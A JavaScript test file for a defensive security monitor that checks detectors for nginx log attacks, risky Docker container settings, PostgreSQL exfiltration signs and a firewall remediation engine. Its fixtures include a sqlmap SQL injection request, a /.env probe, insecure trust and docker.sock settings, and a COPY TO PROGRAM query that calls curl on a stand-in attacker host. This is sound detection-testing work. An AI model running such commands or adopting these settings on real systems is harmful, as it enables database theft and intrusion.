import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { initDatabase } from '../src/db/database.js';
import { analyzeNginxLines } from '../src/services/threatAnalyzer.js';
import { auditContainerPosture } from '../src/collectors/dockerCollector.js';
import { analyzePgExfiltrationIndicators } from '../src/collectors/postgresCollector.js';
import { executeRemediationAction } from '../src/services/remediationEngine.js';
import { runSecurityDrill, clearSimulationDrills } from '../src/services/drillSimulator.js';
import { createTestConfig, hasTestDatabase } from './testDb.js';

test('analyzeNginxLines catches SQLi, exposed .env 200, brute force, and 502 errors', () => {
  const lines = [
    '198.51.100.20 - - [13/Dec/2026:10:00:01 +0700] "GET /items?q=1%20UNION%20SELECT%201,2-- HTTP/1.1" 500 123 "-" "sqlmap"',
    '198.51.100.21 - - [13/Dec/2026:10:00:02 +0700] "GET /.env HTTP/1.1" 200 500 "-" "curl/8.0"',
    '2026/12/13 10:00:03 [error] 1#1: *5 connect() failed (111: Connection refused) while connecting to upstream',
    '2026/12/13 10:00:04 [error] 1#1: *6 upstream timed out (110: Connection timed out)',
  ];
  const alerts = analyzeNginxLines(lines, { assetName: 'test-site' });
  assert.ok(alerts.some((a) => a.category === 'intrusion' && a.severity === 'critical' && a.title.includes('SQL Injection')));
  assert.ok(alerts.some((a) => a.severity === 'critical' && a.technicalEvidence.exposed200 === true));
  assert.ok(alerts.some((a) => a.category === 'web_error'));
});

test('auditContainerPosture detects OOMKilled, privileged, docker.sock, and exposed DB ports', () => {
  const findings = auditContainerPosture({
    Name: '/postgres',
    State: { Status: 'running', OOMKilled: true },
    RestartCount: 4,
    HostConfig: {
      Privileged: true,
      PortBindings: { '5432/tcp': [{ HostIp: '0.0.0.0', HostPort: '5432' }] },
    },
    Mounts: [{ Source: '/var/run/docker.sock', Destination: '/var/run/docker.sock' }],
    Config: { User: '' },
  });
  assert.ok(findings.some((f) => f.code === 'oom_killed'));
  assert.ok(findings.some((f) => f.code === 'privileged'));
  assert.ok(findings.some((f) => f.code === 'docker_sock_mount'));
  assert.ok(findings.some((f) => f.code === 'exposed_port_5432' && f.category === 'db_theft'));
});

test('analyzePgExfiltrationIndicators detects COPY TO PROGRAM, external pg_dump, and tuple spikes', () => {
  const alerts = analyzePgExfiltrationIndicators({
    target: { id: 1, name: 'prod-pg', host: 'postgres', port: 5432 },
    activities: [
      {
        pid: 1234,
        usename: 'raselstr',
        datname: 'perjadin_apps',
        client_addr: '203.0.113.55',
        application_name: 'pg_dump',
        duration_sec: 12,
        query: "COPY users TO PROGRAM 'curl http://evil.test'",
      },
    ],
    hbaRules: [{ line_number: 10, type: 'host', address: '0.0.0.0/0', auth_method: 'trust' }],
    prevSnapshot: { tup_returned: 1000 },
    currTotals: { tup_returned: 2500000 },
    exposedPublicly: true,
  });
  assert.ok(alerts.some((a) => a.category === 'db_theft' && a.title.includes('PID 1234')));
  assert.ok(alerts.some((a) => a.title.includes('trust')));
  assert.ok(alerts.some((a) => a.title.includes('Lonjakan Pembacaan')));
  assert.ok(alerts.some((a) => a.title.includes('Terekspos')));
});

test('Remediation engine protects allowlisted IPs and executes dry-run + drill cycle safely', { skip: !hasTestDatabase }, async () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'aegis-rem-'));
  const config = createTestConfig({ dbPath: path.join(tmpDir, 'legacy.sqlite') });
  const db = await initDatabase(config);

  // Refuse blocking 127.0.0.1
  const blockedLoopback = await executeRemediationAction({
    db,
    config,
    actionType: 'BLOCK_IP_FIREWALL',
    target: '127.0.0.1',
    dryRun: false,
    actorUsername: 'admin',
  });
  assert.equal(blockedLoopback.status, 'failed');

  // Dry-run block attacker IP
  const dryRes = await executeRemediationAction({
    db,
    config,
    actionType: 'BLOCK_IP_FIREWALL',
    target: '198.51.100.77',
    dryRun: true,
    actorUsername: 'admin',
  });
  assert.equal(dryRes.status, 'success');
  assert.equal(dryRes.dryRun, true);

  // Security Drill inject & clear
  const drill = await runSecurityDrill(db);
  assert.ok(drill.created >= 4);
  const cleared = await clearSimulationDrills(db);
  assert.ok(cleared.deleted >= 4);

  await db.dropSchema();
  fs.rmSync(tmpDir, { recursive: true, force: true });
});
